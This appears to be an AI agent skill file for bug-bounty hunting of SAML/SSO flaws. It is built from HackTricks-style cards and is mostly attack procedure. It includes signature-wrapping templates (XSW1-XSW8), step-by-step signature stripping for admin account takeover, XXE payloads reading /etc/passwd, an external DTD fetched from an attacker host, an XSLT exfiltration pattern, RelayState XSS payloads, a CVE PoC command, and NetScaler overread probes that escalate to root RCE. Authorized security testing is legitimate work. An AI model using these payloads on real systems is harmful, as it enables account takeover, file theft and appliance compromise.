---
name: saml
description: "Hunt SAML / SSO attacks. Patterns: XML Signature Wrapping (XSW1-XSW8) — modify Assertion while keeping Signature valid by relocating signed element, comment injection in NameID (admin@target.com<!--evil-->@attacker.com → some parsers see admin@target.com), signature stripping (remove Signature element entirely, server should reject but doesn't), key confusion (signed by attacker's IdP, accepted by SP), audience-restriction not validated, replay attack (same Assertion accepted twice within validity window). Tools: SAML Raider Burp extension, samlmagic, manual XML manipulation. Detection: any /saml endpoint, /Shibboleth.sso, /sso/saml/, Microsoft ADFS endpoints. Validate: account takeover via altered NameID, admin role injection via altered AttributeStatement. Real paid examples on Auth0, Okta, Microsoft, custom SAML implementations. Use when hunting SSO flows, when SAML AssertionConsumerService is reachable, when chaining IdP-trust to SP-impersonation."
---

# saml — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-saml`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from saml) ═══

## 20. SAML / SSO ATTACKS
> SSO bugs frequently pay High–Critical. XML parsers are notoriously inconsistent.

### Attack Surface
```bash
# Find SAML endpoints
cat recon/$TARGET/urls.txt | grep -iE "saml|sso|login.*redirect|oauth|idp|sp"
# Key endpoints: /saml/acs (assertion consumer service), /sso/saml, /auth/saml/callback
```

### Attack 1: XML Signature Wrapping (XSW)
```xml
<!-- BEFORE: valid assertion by user@company.com -->
<saml:Response>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>

<!-- AFTER: inject evil assertion. Signature still validates (covers #legit).
     App processes the FIRST assertion found = evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>  <!-- Attacker-controlled -->
  </saml:Assertion>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid --></ds:Signature>
  </saml:Assertion>
</saml:Response>
```

### Attack 2: Comment Injection in NameID
```xml
<!-- XML strips comments before passing to app -->
<NameID>admin<!---->@company.com</NameID>
<!-- Signature computed over: "admin@company.com" (with comment) -->
<!-- App receives: "admin@company.com" (comment stripped) -->
<!-- Works when signer and processor handle comments differently -->
```

### Attack 3: Signature Stripping
```
1. Decode SAMLResponse: echo "BASE64" | base64 -d | xmllint --format - > saml.xml
2. Delete the entire <Signature> element
3. Change NameID to admin@company.com
4. Re-encode: cat saml.xml | gzip | base64 -w0 (or just base64 -w0)
5. Submit — if server doesn't verify signature presence = admin ATO
```

### Attack 4: XXE in SAML Assertion
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Assertion>
  <NameID>&xxe;</NameID>
</saml:Assertion>
```

### Attack 5: NameID Manipulation
```
Test these NameID values:
- admin@company.com (generic admin)
- administrator@company.com
- support@target.com
- Any email found in disclosed reports for this program
- ${7*7} (SSTI if NameID gets rendered in a template)
```

### Tools
```bash
# SAMLRaider (Burp extension) — automated XSW testing
# BApp Store → SAMLRaider → intercept SAMLResponse → SAML Raider tab

# Manual workflow:
echo "BASE64_SAML" | base64 -d > saml.xml
# Edit saml.xml
base64 -w0 saml.xml  # Re-encode
# URL-encode the result before sending as SAMLResponse parameter
```

### SAML Triage
```
XSW successful   = Critical (ATO any user)
Sig stripping    = Critical (ATO any user)
Comment injection = High (ATO admin)
XXE in assertion = High (file read / SSRF)
NameID manip     = Medium/High (depends on what NameID maps to)
```

---

## Related Skills & Chains

- **`ato`** — SAML XSW with absent audience-restriction validation is the canonical SP-impersonation-of-admin chain. Chain primitive: XSW1 attack relocates signed assertion to a secondary position + injects evil assertion with `NameID=admin@target.com` in primary position + SP processes first assertion (the evil one) + SP doesn't validate `<AudienceRestriction>` so an assertion intended for IdP-A is accepted by SP-B → admin ATO across federated tenant boundary.
- **`auth-bypass`** — SAML signature-stripping is the textbook auth-bypass pattern; this skill provides the SAML mechanics, auth-bypass provides the broader bypass-discipline. Chain primitive: capture valid SAMLResponse → regex-strip `<ds:Signature>` element entirely → modify `<NameID>` to admin → re-encode base64 → POST to `/saml/acs` → SP wantAssertionsSigned=false silently accepts → admin session issued without any cryptographic challenge.
- **`oauth`** — SAML-fronted OAuth issuers turn assertion-level bugs into token-level ATO. Chain primitive: SP issues OAuth bearer tokens after SAML assertion validation + XSW alters NameID to admin → SP's token endpoint issues OAuth token bearing admin claims → all downstream OAuth-scoped APIs (admin API, billing API, user-management API) grant admin access from a single forged assertion.
- **`xxe`** — SAML assertions ARE XML; XXE in the assertion parser is a separate chain on top of XSW. Chain primitive: SAML parser without `disallow-doctype-decl` + `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` in assertion + `<NameID>&xxe;</NameID>` → SP renders/logs NameID → /etc/passwd contents leak in error response or audit log → file-read primitive on SAML SP infrastructure.
- **`security-arsenal`** — Pull the SAML/XSW Payload Catalog (XSW1-XSW8 templates, comment-injection variants for libxml/Xerces/MSXML parser differences, signature-wrapping with multiple Reference elements, key-confusion payloads where attacker-IdP-signed assertions are accepted by trust-naive SPs) and the always-rejected list for "SAMLResponse accepted on the wrong endpoint" claims that don't actually validate.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on a SAML "vulnerability" that only modifies non-security-relevant attributes (display name, locale) without altering NameID, AuthnContext, or role-bearing AttributeStatements. Theoretical XML manipulation that doesn't cross an authorization boundary is Informational, not Critical — the auth-decision-changing step is the gate.

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-recon-auth.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_2 technique cards folded into this skill:_

- `saml-attacks.md`
- `saml-basics.md`

## Cards

<!-- card:saml-attacks.md -->
### ▸ SAML Attacks
*source: `methodology/cards/vuln/saml-attacks.md`*

# SAML Attacks

`pentesting-web/saml-attacks/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/saml-attacks/README.md)

> Attacks against SAML SSO — signature wrapping/exclusion, canonicalization vs application text differentials, certificate faking, recipient confusion, XXE/XSLT, RelayState rXSS, and NetScaler/appliance memory-overread CVEs — enabling authentication bypass and impersonation of arbitrary federated users.

## Fire when you see (fingerprints)
- Login flow POSTs a `SAMLResponse` (and often `RelayState`) form field to an ACS/callback endpoint
- Base64 + deflate-encoded XML blobs in the auth flow (URL-decode → Base64 → raw inflate = XML)
- XML containing `samlp:Response`, `saml:Assertion`, `saml:NameID`, `ds:Signature`, `SubjectConfirmationData/@Recipient`, `AudienceRestriction`, `Conditions`
- SP/IdP endpoints: `/saml/login`, `/cgi/samlauth`, `/wsfed/passive`, `/oidauth/*`, `/cgi/logout`
- NetScaler/Citrix artifacts: `NSC_TASS`/`NSC_AAAC` cookies, `/logon/LogonPoint/tmindex.html`, `/vpn/js/rdx/core/rdx.js`, `Citrix-ns-orig-srcip` header
- Known vulnerable stacks: Ruby-SAML (GitLab SSO), xml-crypto, samlify, python3-saml, REXML<=3.2.4, goxmldsig, OpenSAML
- SP software exposing SAML even when SSO unconfigured (SolarWinds WHD, Synology DSM)


## Detection
- Collect & decode: capture SAMLResponse in SSO POST, URL decode → Base64 decode → raw inflate to raw XML
- SAMLExtractor: feed URL/URL-list to discover SAML consumer endpoints across subdomains
- XML round-trip test (parser differential): parse then serialize+reparse (e.g. REXML) and check if first child element changes
- Signature-exclusion 3-way compare: valid signed baseline vs corrupted SignatureValue vs ALL response+assertion signatures removed — only last succeeding = validator-branch bypass
- Verified-node differential: compare 4 outputs — referenced node, canonical bytes, sig library's verified node, final application string — for NameID/identity attributes
- Certificate faking via SAML Raider: self-sign a clone of the original cert and re-sign message/assertion
- Fail-open test: hit ACS while SSO disabled/never-configured/cert unset; omit `Conditions` entirely to skip time checks
- NetScaler CVE patch oracles (fixed-length probes ONLY, never sweep): BishopFox CVE-2026-8452-check (575B vs 35B control), CVE-2026-19490-check (ctx= + 16 null bytes = 20 decoded), watchTowr CVE-2026-8451, `/wsfed/passive?wctx` (no =) overread


## Exploitation
- XSW #1-#8: inject forged Response/Assertion elements that keep the signature valid but make application logic consume attacker nodes (enveloping/detached/Extensions-schema variants; XSW#7 abuses less-restrictive Extensions element vs OpenSAML)
- Canonicalization-vs-application text differential: insert processing instructions `<?p ?>`, comments `<!--x-->`, split text nodes, CDATA, mixed content into NameID so sig layer verifies one string while app consumes another → ATO on identity-linking
- Signed-error-response reuse: a genuinely signed error Response authorizing an assertion found elsewhere (require StatusCode=Success on the SAME verified response)
- Apply wrapping/verified-node tests to AuthnRequest, AttributeQuery, LogoutRequest — not just login responses (attribute disclosure / session termination)
- Ruby-SAML CVE-2024-45409: obtain ANY IdP-signed SAMLResponse, patch IDs/NameID/conditions + rewrite sig references/digests so validation passes while SP consumes attacker fields → auth as arbitrary user
- XML Signature Exclusion: remove ALL Signature elements; fail-open SP skips verification
- Certificate faking: sign with self-signed cert; SP that doesn't validate trust accepts it
- XXE: SAML responses are deflated+b64 XML — inject DOCTYPE/ENTITY (file:///etc/passwd, external DTD); `Reference URI`/`RetrievalMethod` can trigger external fetch if remote URI resolution permitted
- XSLT via SAML: transforms run BEFORE signature verification — self-signed/invalid sig suffices; `ds:Transform` XSLT reads files (unparsed-text) or exfils to attacker URL
- Token Recipient Confusion (SAML-TRC): valid session at SP-Legit, intercept its SAMLResponse, redirect to SP-Target sharing the same IdP → access under same account
- Fail-open SSO (unconfigured handler / null cert): submit schema-valid UNSIGNED SAMLResponse with Status=Success + attacker NameID → auth as existing federated user (SolarWinds CVE-2026-28323, Synology DS925+)
- RelayState rXSS: newline-inject CRLF into decoded RelayState, override `Content-Type: text/html`, inject `<svg/onload=alert(1)>`; deliver via CSRF auto-POST
- XSS in logout `base` param (Uber oidauth): `base=javascript:alert(123);`
- NetScaler memory overread CVEs: CVE-2026-3055 `/wsfed/passive?wctx` valueless-param leaks process memory in NSC_TASS; CVE-2026-8451/8452 PrefixList overread; CVE-2026-19490 RelayState-length-as-disposition → anonymous session → SSRF proxy
- Pre-auth XSLT transform bomb & quadratic canonicalization DoS (processing happens before auth)


## Escalation
- Signature bypass / forged assertion → authenticate as arbitrary existing user including DOMAIN\Administrator or user@domain directory identities
- NetScaler CVE-2026-19490 anonymous Gateway session → clientless-VPN SSRF proxy (if defaultAuthorizationAction=ALLOW) → reach internal NITRO API → with mgmt creds, cron: file interface → root RCE
- Memory overread → recover active admin session cookie → replay → authenticated appliance control
- Comment-truncation NameID differential → link attacker external identity to existing username/email → full ATO


## Bypasses
- XSW#7/#8 use less-restrictive schema elements (Extensions) to defeat schema-validation countermeasures (esp. OpenSAML)
- Missing-signature treated as 'nothing to verify' bypasses the validator branch (distinct from bad-signature rejection)
- XSLT/canonicalization run before signature verification → invalid/self-signed sig still processed
- Whitespace-only `<Issuer>` satisfies `issuer != null` then trims to '' matching empty configured issuer
- Omit `Conditions` entirely to skip time validation that only runs when Conditions present
- Valueless `?wctx` (no `=`) exercises different parser state than `?wctx=`
- RelayState base64 that decodes to CRLF header/body injection bypasses server-side decode


## Payloads
```
<saml:NameID><?p not-an-?>admin@example.com</saml:NameID>  (xml-crypto PI differential)
DOCTYPE foo [ <!ENTITY file SYSTEM "file:///etc/passwd"> <!ENTITY dtd SYSTEM "http://attacker/text.dtd"> ]  inside SAMLResponse
ds:Transform Algorithm=.../REC-xslt-19991116 with xsl:stylesheet unparsed-text('/etc/passwd') exfil to attacker URL
RelayState=DQpDb250ZW50LVR5cGU6IHRleHQvaHRtbA0KDQoNCjxzdmcvb25sb2FkPWFsZXJ0KDEpPg== (b64 of CRLF + Content-Type:text/html + <svg/onload=alert(1)>)
oidauth/prompt?base=javascript%3Aalert(123)%3B
GET /wsfed/passive?wctx HTTP/1.1  (valueless param memory overread)
python3 CVE-2024-45409.py -r response.url_base64 -n admin@example.com -o response_patched.url_base64
XSLT DoS: xsl:call-template name=d with n=27 → 2^27 nodes before sig rejection
ctx= + \x00*16 (20 decoded bytes) in RelayState for CVE-2026-19490 oracle
```


## Tools
- SAML Raider (Burp extension) — parse, apply XSW, Remove Signatures, Send Certificate to Certs, Save and Self-Sign, (Re-)Sign Message/Assertion, XSLT/XXE PoC
- SAMLExtractor — discover SAML consumer endpoints / mass-scan subdomains
- Synacktiv CVE-2024-45409.py PoC (`-r response -n admin@example.com -o patched`)
- BishopFox CVE-2026-8452-check (575B/35B oracle)
- BishopFox CVE-2026-19490-check
- watchTowr CVE-2026-8451 PoC
- NetScaler CLI triage: show authentication vserver/samlAction/samlIdPProfile, show ns version, show ns runningConfig | grep saml


## Notes
- A valid XML signature protects ONLY the signed object — SP must consume that exact object AND independently check Success status, NotBefore/NotOnOrAfter, AudienceRestriction=this SP, Destination=this ACS, Issuer=trusted IdP, InResponseTo=pending request. Mutate each independently.
- Test success AND error responses separately; a signed error Response must not authorize an assertion found elsewhere
- Missing trust material (cert null/empty/deleted) must fail CLOSED, never skip verification; look for `if mode in {response,assertion,both} verify(...)` with no rejecting else
- Forged NameID must survive post-parse account-resolution/canonical-name checks; prefer a known existing account over auto-provisioned unknown
- NetScaler exposure is per Gateway/AAA VIP + policy binding, not per appliance; an endpoint responding does NOT prove the vulnerable parser was reached
- DO NOT sweep probe lengths on production NetScaler — specific lengths crash nsppe/reboot via pitboss; use only the validated fixed-length detectors
- Appliance restart/uptime cannot distinguish failed vs successful exploit — persistent files (e.g. /var/vpn/theme/x.php) and NSPPE-* cores are stronger evidence
- Unterminated/unquoted SAML attribute overread: quoted values stop correctly but unquoted error-recovery only stops on space/>/NUL → over-reads later XML/heap into reflected sinks (cookies, logs, redirects)


## Diagrams to review (not in text)
- `../../images/image (1001).png` — Diagram of how REXML parsed the ORIGINAL XML document (first child = Y) — shows the tree the signature sees before round-trip; open to see exact node structure
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1001).png
- `../../images/image (445).png` — Diagram of how REXML saw the SAME document AFTER parse+serialize round-trip (first child = Z) — visualizes the differential the text only summarizes numerically
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (445).png
- `../../images/image (506).png` — XSW #1 structure diagram — new root element wrapping the signature; open to see exact placement of evil Response/Assertion/Subject vs legitimate
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (506).png
- `../../images/image (466).png` — XSW #2 structure diagram — detached-signature variant node layout
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (466).png
- `../../images/image (120).png` — XSW #3 structure diagram — evil Assertion at same hierarchy level as original
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (120).png
- `../../images/image (551).png` — XSW #4 structure diagram — original Assertion nested as child of duplicated evil Assertion
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (551).png
- `../../images/image (1030).png` — XSW #5 structure diagram — copied Assertion envelopes the Signature (non-standard)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1030).png
- `../../images/image (169).png` — XSW #6 structure diagram — copied Assertion envelopes Signature which envelopes original Assertion (nested)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (169).png
- `../../images/image (971).png` — XSW #7 structure diagram — copied Assertion inside an Extensions element to bypass schema validation
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (971).png
- `../../images/image (541).png` — XSW #8 structure diagram — original Assertion as child of a less-restrictive element (reverse of #7)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (541).png


## Related
- pentesting-web/saml-attacks/saml-basics.md
- pentesting-web/xxe-xee-xml-external-entity.md (XML signature references Reference URI/RetrievalMethod)
- pentesting-web/xslt-server-side-injection
- pentesting-web/crlf-0d-0a.md
- network-services-pentesting enterprise VPN / NetScaler appliances



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Unterminated/unquoted SAML attribute overread (CVE-2026-8451, watchTowr): the card keeps the CONCEPT in Notes but drops the concrete detection payloads from the raw — the malformed `AuthnRequest` that replaces the unquoted-attribute separator with newline/tab (AssertionConsumerServiceURL=11\nID=22) and the end-of-request unterminated-attribute shape, plus the request-length-shaping trick to move leaked bytes to a more useful heap position. A hunter working only from the card knows the bug exists but has no test string to reproduce it. Card Payloads should add the newline-separator malformed AuthnRequest and the trailing-unterminated-attribute payload.
- End-to-end forged-response ACS workflow for stateful SPs: raw gives an explicit procedure (GET login page to retain session cookie, parse live form action + CSRF token, build schema-valid unsigned Response, base64 for HTTP-POST binding, POST CSRF+SAMLResponse with same cookie jar, then verify on a protected resource) and warns that auto-provisioned unknown NameIDs yield authenticated-but-unusable sessions. Card compresses this to a single Notes line; the operational cookie-jar/CSRF-token requirement that makes a fail-open PoC actually land is weakened.


## XSW attack-shape reference (transcribed from the 8 flagged diagrams, read 2026-12-03)
_Signature-wrapping: place an attacker (evil) element so the VALIDATOR verifies the original signed node while the APPLICATION consumes the evil one. Response-signed = XSW1–2; Assertion-signed = XSW3–8. Test each with SAML Raider; success = SP authenticates the evil Subject while signature validation still passes._
- **XSW1** (Response sig): add an evil `Response` (ID=_evil) as the new root, wrapping the original signed `Response` (ID=_8c3b, `Reference URI=#_8c3b`); evil carries its own Assertion/Subject.
- **XSW2** (Response sig): as XSW1 but **detached** signature — `Reference`→ original `Response` ID=_8c3b, the `Signature` relocated as a sibling rather than enveloped.
- **XSW3** (Assertion sig): insert an evil `Assertion` (ID=_evil) as a sibling **above** the original signed `Assertion` (ID=_b615) at the same depth; processor takes the first (evil), validator verifies the original.
- **XSW4** (Assertion sig): as XSW3 but the original signed `Assertion` is nested as a **child** of the evil `Assertion`.
- **XSW5** (Assertion sig): evil `Assertion` copy; the original's `Signature` is moved so the **copied Assertion envelopes the Signature** (`Reference`→#_b615).
- **XSW6** (Assertion sig): evil `Assertion` envelopes the `Signature`, which in turn envelopes the original `Assertion` (deeper nesting of #_b615).
- **XSW7** (Assertion sig): add an `Extensions` element (less-restrictive schema) holding an evil `Assertion` with the **same ID** as the original — bypasses schema / ID-uniqueness checks.
- **XSW8** (Assertion sig): place the original signed `Assertion` inside an `Object` element within the `Signature` (another less-restrictive container).

---

<!-- card:saml-basics.md -->
### ▸ SAML Basics and Signature Structure
*source: `methodology/cards/vuln/saml-basics.md`*

# SAML Basics and Signature Structure

`pentesting-web/saml-attacks/saml-basics.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/saml-attacks/saml-basics.md)

> Foundational SAML 2.0 Web Browser SSO flow, request/response message anatomy, and XML Signature types needed to understand and attack SP assertion validation.

## Fire when you see (fingerprints)
- SAMLRequest / SAMLResponse / RelayState parameters
- 302 redirect to IdP with DEFLATE+base64+URL-encoded SAMLRequest in Location query (HTTP-Redirect binding)
- POST to Assertion Consumer Service (ACS) URL with SAMLResponse (HTTP-POST binding)
- XML samlp:AuthnRequest, samlp:Response, saml:Assertion, ds:Signature elements
- AssertionConsumerServiceURL, Destination, ProtocolBinding, saml:Issuer attributes


## Detection
- Map the SP-initiated flow: resource access -> SAML Request -> redirect to IdP -> auth -> SAML Response -> POST to ACS -> access granted
- Identify how many ds:Signature elements exist (message vs assertion) and which element SignedInfo actually references
- Inspect whether RelayState is bound/validated before use as post-login destination
- Decode SAMLRequest (URL-decode, base64-decode, inflate) to read AuthnRequest


## Exploitation
- Attack surface framing: verify the app consumes the exact element referenced by SignedInfo, not merely that some valid Signature exists in the document
- RelayState unbound/unvalidated -> open redirect or state confusion
- Understand enveloped/enveloping/detached signature placement to craft signature-wrapping style manipulations (covered on sibling pages)


## Escalation
- SP session establishment / authentication bypass via assertion manipulation (detailed on dedicated SAML attack pages)


## Bypasses
- Finding a valid Signature somewhere in the document is insufficient validation - target apps that validate signature cryptographically but consume a different (attacker-injected) element


## Tools
- SAML Raider / Burp (implied by methodology reference)


## Notes
- SAML 2.0 defines assertions/protocols/bindings/profiles in XML; OAuth 2.0 is authorization (not auth), OIDC adds identity on top
- Enveloped signatures on Response and/or Assertion are the most common in practice
- XML Signature structure: SignedInfo(CanonicalizationMethod, SignatureMethod, Reference(Transforms, DigestMethod, DigestValue)), SignatureValue, optional KeyInfo, optional Object


## Related
- OAuth
- OpenID Connect
- XML signature wrapping (sibling SAML pages)

---

